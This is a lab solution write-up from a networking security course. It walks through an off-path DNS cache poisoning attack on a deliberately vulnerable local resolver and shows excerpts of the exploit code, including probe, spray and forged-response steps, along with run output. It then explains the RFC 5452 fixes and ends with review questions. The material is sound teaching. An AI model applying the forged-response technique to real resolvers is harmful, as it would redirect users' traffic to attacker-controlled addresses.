# Solution — Lab 02.2 DNS cache poisoning (off-path)

> **Spoiler warning.** Try the [LAB.md](LAB.md) hints first — especially working out *what entropy an off-path attacker has to guess* before you read this.
>
> **Time to follow along:** 30–45 minutes.
> **Where to run it:** everything runs from `modules/02-networking/labs/dns-poisoning/`. Python 3.9+, stdlib only. Everything binds to `127.0.0.1`.

---

## 1. The bug in one paragraph

`vulnerable/resolver.py` gives an **off-path** attacker almost nothing to guess. Three lines do the damage: the resolver binds **one fixed upstream source port** (`self.out.bind(("127.0.0.1", src_port))`), it uses **sequential transaction IDs** (`self.txid = (self.txid + 1) & 0xFFFF`), and it accepts the first reply whose TXID matches with **no check** that the packet came from the server it asked or that the question matches (`if r["id"] != self.txid: continue` is the *only* validation, and `_src` is explicitly ignored). An attacker who owns a domain (`attacker.test`) makes the resolver query *their* name server, which reveals the current port and TXID; they then know the *next* TXID, know the port, and only need to land a forged `bank.test → 6.6.6.6` packet during the 300 ms it takes the real authoritative server to answer.

---

## 2. Background you need

Read **Module 02 README** on DNS and RFC 5452. The DNS message (see `common/dnsmsg.py`):

```
+---------------------+
| Header (12 bytes)   |  ID(16) | flags(16) | QD AN NS AR counts
+---------------------+
| Question            |  QNAME labels | QTYPE | QCLASS
+---------------------+
| Answer RRs          |  NAME | TYPE | CLASS | TTL(32) | RDLENGTH | RDATA
+---------------------+
```

`bank.test` encodes as `04 'bank' 04 'test' 00`. Query flags are `0x0100` (RD=1); response flags `0x8180` (QR=1, RD=1, RA=1). A forged response only needs to match the header ID and the question for a naive resolver to swallow it.

The attacker is **off-path**: they never see the resolver↔upstream traffic. Their only edge is *predictability*. The whole lab is a lesson in **entropy**: every field the resolver fails to validate is a field the attacker doesn't have to guess.

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/02-networking/labs/dns-poisoning
```

### Step 1 — Start the upstream and the vulnerable resolver

```bash
python3 common/upstream.py --port 18302 --delay 0.3 >/tmp/up.log 2>&1 &
python3 vulnerable/resolver.py --port 18301 --upstream 18302 --src-port 18303 \
        --delegate attacker.test=18304 >/tmp/res.log 2>&1 &
sleep 0.6
```

`--delay 0.3` makes the authoritative server answer after 300 ms — that is the attacker's race window. `--delegate attacker.test=18304` tells the resolver to send queries for `attacker.test` to port 18304 (the attacker's own name server).

### Step 2 — Confirm the resolver works, but **do not query `bank.test` yet**

```bash
python3 -c "import sys,socket;sys.path.insert(0,'common');import dnsmsg as d;\
s=socket.socket(2,2);s.settimeout(3);s.sendto(d.query(7,'mail.bank.test'),('127.0.0.1',18301));\
print(d.parse(s.recv(512)))"
```

Real output:

```
{'id': 7, 'qr': True, 'rcode': 0, 'qname': 'mail.bank.test', 'qtype': 1, 'answers': [('mail.bank.test', '93.184.216.35', 300)]}
```

> **Pitfall (important):** sanity-check with `mail.bank.test`, **not** `bank.test`. If you resolve `bank.test` here, it lands in the cache (TTL 300 s) and the exploit has nothing to race — you'll see `EXPLOIT FAILED: resolver returned the genuine address` even though the resolver is vulnerable. This is exactly why `test.sh` uses `mail.bank.test` for its sanity probe.

### Step 3 — Run the off-path attack

```bash
python3 exploit/poison.py --resolver 18301 --attacker-ns 18304
```

Real output:

```
[*] resolver queried us: sport=18303 txid=58282
[*] resolver queried us: sport=18303 txid=58283
[*] source port fixed: True; txid step: 1
[*] sprayed 50 forged answers to port 18303 (txids 58284..58333)
[*] victim lookup bank.test -> 6.6.6.6
EXPLOIT SUCCEEDED: resolver cache poisoned
```

And the resolver's own log (`/tmp/res.log`) shows the poison landing:

```
vulnerable resolver on 127.0.0.1:18301 (upstream src port 18303)
  36522 asked mail.bank.test -> 93.184.216.35 (upstream)
  51917 asked probe1-38a7ab.attacker.test -> 203.0.113.7 (upstream)
  36362 asked probe2-77f7a4.attacker.test -> 203.0.113.7 (upstream)
  40375 asked bank.test -> 6.6.6.6 (upstream)       ← forged answer accepted
  38956 asked bank.test -> 6.6.6.6 (cache)          ← every future client is poisoned
```

**What it means / under the hood:**

```
 attacker            resolver (sport 18303)          attacker NS        real upstream
    │ probe1.attacker.test │                              │                   │
    │─────────────────────▶│── id=58282 from :18303 ─────▶│ (logs port+txid)  │
    │ probe2.attacker.test │                              │                   │
    │─────────────────────▶│── id=58283 from :18303 ─────▶│ port fixed, txid+1│
    │ trigger: bank.test   │                              │                   │
    │─────────────────────▶│── id=58284 from :18303 ──────────── 300ms ──────▶│
    │ spray ids 58284..58333 "bank.test A 6.6.6.6 TTL 1d"  │                   │
    │═════════════════════▶│ first id match wins (58284)  │                   │
    │                      │◀── real answer 93.184.216.34 (too late, ignored) │
```

The attacker guesses **zero bits**: the port is observed (fixed), the next TXID is `last+1`, the source IP isn't checked. 50 sprayed packets covering the next 50 TXIDs is overkill — only one needs to match, and `58284` does.

### Step 4 — Patch and re-run

Kill the vulnerable resolver and start the patched one with the **same flags**:

```bash
python3 patched/resolver.py --port 18301 --upstream 18302 --src-port 18303 \
        --delegate attacker.test=18304 >/tmp/res.log 2>&1 &
sleep 0.6
python3 exploit/poison.py --resolver 18301 --attacker-ns 18304
```

Real output:

```
[*] resolver queried us: sport=37541 txid=47848
[*] resolver queried us: sport=54871 txid=59132
[*] source port fixed: False; txid step: 11284
[*] sprayed 50 forged answers to port 54871 (txids 59133..59182)
[*] victim lookup bank.test -> 93.184.216.34
EXPLOIT FAILED: resolver returned the genuine address
```

The attacker's own probe output tells the story: `source port fixed: False` and the TXID jumps by a random 11284 instead of 1. The spray targets port 54871 — the port the *probe2* query used — but the patched resolver opened a **fresh socket per query and already closed it**, and the real `bank.test` query used a different random port the attacker never saw.

---

## 4. The exploit, explained line by line

`exploit/poison.py` has four phases.

**Phase 1 — learn the state.** The attacker runs an authoritative server for `attacker.test` that records how the resolver talks to it:

```python
seen.append({"txid": q["id"], "sport": addr[1], "qname": q["qname"]})
```

It fires two probes so it can see the *pattern*, not just one value:

```python
for i in (1, 2):
    ask(a.resolver, f"probe{i}-{secrets.token_hex(3)}.attacker.test")
...
fixed_port = seen[0]["sport"] == seen[1]["sport"]
step = (seen[1]["txid"] - seen[0]["txid"]) & 0xFFFF
```

Against the vulnerable resolver this prints `fixed: True; step: 1` — the attacker now knows everything.

**Phase 2 — trigger** the lookup to poison, then **phase 3 — spray** the next `window` TXIDs at the known port:

```python
trigger.sendto(dnsmsg.query(secrets.randbits(16), a.target), ("127.0.0.1", a.resolver))
for k in range(1, a.window + 1):
    forged = dnsmsg.response((last["txid"] + k) & 0xFFFF, a.target, EVIL_IP, ttl=86400)
    spray.sendto(forged, ("127.0.0.1", last["sport"]))
```

Note the **TTL of 86400** on the forged record: the poison sticks for a day. The real answer (300 ms later) is ignored because a matching TXID already arrived.

**Phase 4 — verify** by resolving as an innocent client would:

```python
ip = ask(a.resolver, a.target)
if ip == EVIL_IP:
    print("EXPLOIT SUCCEEDED: resolver cache poisoned")
```

On the real internet the forged packets would also need a **spoofed source IP** (the real server's). Here everything is loopback, so no IP spoofing is needed — the lab isolates the *entropy* problem from the *spoofing* problem.

---

## 5. The fix, explained

`patched/resolver.py` implements the RFC 5452 defenses. Vulnerable vs patched, side by side:

| | Vulnerable | Patched |
|---|---|---|
| Source port | `self.out.bind(("127.0.0.1", src_port))` — one fixed port for life | `out.bind(("127.0.0.1", 0))` — **new random ephemeral port per query** (~2¹⁵ on Linux) |
| TXID | `txid = (txid + 1) & 0xFFFF` — sequential | `txid = secrets.randbits(16)` — **CSPRNG**, 2¹⁶ |
| Case | name sent as-is | `qname = randomize_case(name)` — **0x20 encoding**, +1 bit per letter, echoed verbatim |
| Validation | `if r["id"] != self.txid: continue` (only) | `if (src != server or not r["qr"] or r["id"] != txid or r["qname"] != qname or r["qtype"] != A): continue` |
| Caching | caches every record returned | `good = [... if n.lower() == name]` — **bailiwick**: only the exact name asked |
| On bad packet | n/a | **drops and keeps waiting** for the genuine reply (FIX 6) |

Why each change matters:

- **Random port + random TXID** multiply: the forger now needs ≈ 2¹⁵ × 2¹⁶ ≈ 2³¹ guesses, plus ~2⁸ for the case pattern of `bank.test` — on the order of 2³⁹ combinations inside one RTT, versus ≈ 2⁰ before.
- **Source-address check** (`src != server`) means a reply from anywhere but the exact server we queried is dropped outright.
- **Bailiwick** stops a Kaminsky-style forged answer from planting records for *other* names (e.g. an authority/glue section claiming the NS for the whole zone).
- **Drop-and-keep-waiting** denies the attacker cheap retries: a wrong packet doesn't make the resolver fail and re-query.

> **Under the hood — why you never see `dropped forged/stray reply` in the log here.** The patched resolver prints that line only when a forged packet reaches a *live* upstream socket. In this lab the spray is aimed at the port the attacker saw during *probe2*, but that socket was closed the instant the probe finished (`with socket.socket(...) as out:`). The real `bank.test` query runs on a brand-new random port the attacker never observed, so the forged packets hit a closed port and the kernel discards them before the resolver ever sees them. Port randomization defeats the attack *before* validation even runs.

**What the patch does NOT cover** (straight from the README, and worth internalising):

- An **on-path** attacker (same Wi-Fi, compromised router, ISP) *sees* the query and copies the TXID, port, and case. Only **DNSSEC** (signed records validated to the root trust anchor) or an authenticated encrypted transport (**DoT/DoH**, and only for the stub→resolver leg) defeats that.
- **SAD DNS** (2020) and fragmentation side channels that infer the open ephemeral port via ICMP rate-limit behaviour. Mitigations: randomized ICMP limits, DNS cookies (RFC 7873).
- NAT devices that de-randomize source ports on egress.

---

## 6. Verify

```bash
bash test.sh
```

Real output (trimmed with `...`):

```
== vulnerable ==
[*] source port fixed: True; txid step: 1
[*] sprayed 50 forged answers to port 18303 (txids 41652..41701)
[*] victim lookup bank.test -> 6.6.6.6
EXPLOIT SUCCEEDED: resolver cache poisoned
      resolver|   52217 asked bank.test -> 6.6.6.6 (upstream)
      ...
== patched ==
[*] source port fixed: False; txid step: 52157
[*] victim lookup bank.test -> 93.184.216.34
EXPLOIT FAILED: resolver returned the genuine address
      resolver|   36122 asked bank.test -> 93.184.216.34 (upstream)
PASS
```

Exit code `0`. The harness picks four free ports in 18300–18399 itself, so you can run it repeatedly.

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `EXPLOIT FAILED` against the *vulnerable* resolver | You queried `bank.test` yourself first; it's cached | Use `mail.bank.test` for sanity checks; restart the resolver to clear the cache |
| `EXPLOIT FAILED: resolver never queried our name server` | `--attacker-ns` port doesn't match the `--delegate attacker.test=PORT` the resolver was started with | Make the two ports equal |
| `resolver not answering` in test.sh | upstream didn't come up, or port clash | Check `/tmp/up.log`; ensure ports are free |
| Patched resolver shows `dropped forged/stray reply` lines | A forged packet happened to hit a still-open socket (timing) | Expected and harmless — the packet still fails the full validation and is dropped |
| `address already in use` | A previous run's process is still bound | `kill` the leftover `upstream.py`/`resolver.py` PIDs |
| Poison "works" but innocent client still gets the real IP | TTL expired or cache cleared between spray and check | The forged TTL is 86400; make sure you didn't restart the resolver between steps |

---

## 8. Check your understanding

<details><summary>1. The attacker is off-path and never sees the resolver↔upstream traffic. How do they learn the TXID and source port?</summary>

By owning a domain. The `--delegate attacker.test=PORT` makes the resolver send queries for `*.attacker.test` to the attacker's own name server. When the attacker makes the resolver look up `probe1.attacker.test`, the resolver's query arrives at the attacker's server, revealing the source port and TXID directly. Two probes reveal the *pattern* (fixed port, +1 TXID), so the attacker can predict the next query's parameters.
</details>

<details><summary>2. Why is a fixed source port almost as bad as a fixed TXID?</summary>

Entropy multiplies. With a random port *and* random TXID the forger must match both simultaneously (≈ 2³¹). Fix the port and you remove ~15 bits — the forger only has to cover the 16-bit TXID space, which is feasible with a spray on a fast link. The two defenses are only strong together.
</details>

<details><summary>3. What does 0x20 (random-case) encoding add, given the name is public anyway?</summary>

The *name* is public, but the specific **case pattern** the resolver chose for this one query (e.g. `bAnK.tEsT`) is not — it's fresh entropy, ~1 bit per letter. Authoritative servers echo the question verbatim, so the genuine reply has the right case but a forger has to guess it. It's a cheap, deploy-anywhere entropy boost that needs no protocol changes.
</details>

<details><summary>4. The patched resolver stops this attack. Why isn't it "secure against DNS spoofing"?</summary>

It only defeats **off-path** forgery, which relies on predictability. An **on-path** attacker sees the real query and copies every field (port, TXID, case) — no guessing needed. Defeating that requires cryptographic authentication of the data (DNSSEC) or of the channel (DoT/DoH), not more entropy.
</details>

<details><summary>5. What is the bailiwick rule and which attack does it stop?</summary>

Bailiwick: only cache records for names within the zone you actually asked about — here, only the exact name queried (`n.lower() == name`). It stops Kaminsky-style poisoning, where a forged answer to `random123.bank.test` carries an authority/glue section redelegating the *whole* `bank.test` zone (or claims an A record for `www.bank.test`) to the attacker's IP. Without bailiwick, one accepted forgery poisons far more than the name queried.
</details>
